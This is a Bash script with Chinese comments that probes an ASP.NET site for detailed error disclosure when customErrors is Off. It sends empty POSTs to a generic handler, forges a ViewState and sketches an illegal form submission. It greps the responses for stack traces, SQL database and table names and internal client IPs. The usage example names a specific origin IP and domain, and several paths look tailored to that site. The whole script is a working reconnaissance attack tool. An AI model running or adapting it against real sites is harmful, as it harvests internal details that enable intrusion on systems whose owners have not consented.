#!/usr/bin/env bash
# ASP.NET customErrors=Off 详细错误泄露探测（.ashx generic handler + .aspx WebForms 双入口）
# 用法: bash aspnet_customerrors_off_error_leak.sh <IP> <HOST> [场景: ashx|aspx|all]
# 例:   bash aspnet_customerrors_off_error_leak.sh 47.101.41.163 icaipu.cn all
set -u
IP="${1:?源站IP}"; HOST_H="${2:?Host 头(域名)}"; MODE="${3:-all}"
BASE="http://${IP}"
H=(-H "Host: ${HOST_H}")

echo "== 0. 指纹 =="
curl -sk -D- -o /dev/null "${H[@]}" "${BASE}/"
echo
echo "-- 常见 ASP.NET 路径存活 --"
for p in /Handler/ /Handler/WebHandler.ashx /Apply.aspx /User/OrderList.aspx /favicon.ico /WebResource.axd /Trace.axd; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "${H[@]}" "${BASE}${p}")
  echo "${code}  ${p}"
done

if [[ "$MODE" == "ashx" || "$MODE" == "all" ]]; then
  echo
  echo "== 1. generic handler 空参 → NullReferenceException 栈 =="
  # 不用 -q（WebHandler.ashx 的空参分支）：
  for m in checkname "" ; do
    echo "--- POST /Handler/WebHandler.ashx/${m}"
    curl -sk "${H[@]}" -X POST --data '' "${BASE}/Handler/WebHandler.ashx/${m}" \
      | sed -n '1,60p' | grep -iE 'Exception|customErrors|\.NET Framework|ASP\.NET 版本|YouHuo|[A-Za-z]+\.[A-Za-z]+\(|Client IP|Path:' 
  done
fi

if [[ "$MODE" == "aspx" || "$MODE" == "all" ]]; then
  echo
  echo "== 2. 伪造 ViewState → ViewStateException + Client IP =="
  curl -sk "${H[@]}" -X POST --data '__VIEWSTATE=x' "${BASE}/User/OrderList.aspx" \
    | grep -iE 'ViewState|Client IP|Path:|Exception' | head -20

  echo
  echo "== 3. WebForms 提交非法值 → SqlException 回显 库名.表名 + BLL 栈 =="
  echo "   （需先 GET 页面抓真实 __VIEWSTATE/__EVENTVALIDATION，字段名按页面 input 名替换）"
  # 示意：字段名必须来自目标页面，切勿照抄
  # curl -sk "${H[@]}" -X POST "${BASE}/Apply.aspx" \
  #   --data-urlencode "__VIEWSTATE=<从GET页面复制>" \
  #   --data-urlencode "__EVENTVALIDATION=<从GET页面复制>" \
  #   --data-urlencode "__VIEWSTATEGENERATOR=<同上>" \
  #   --data-urlencode "txt_username=zz" \
  #   --data-urlencode "txt_password=x" \
  #   --data '' | grep -iE 'SqlException|dbo\.|BLL|Exception'
fi

echo
echo "== 判据：见到 'customErrors mode=\"Off\"' / 'Namespace.Class.Method(...) +偏移' /"
echo "        'SqlException (0x80131904)' + 'xxx.dbo.表名' / 'Client IP: 10.|172.|192.' 即成立 =="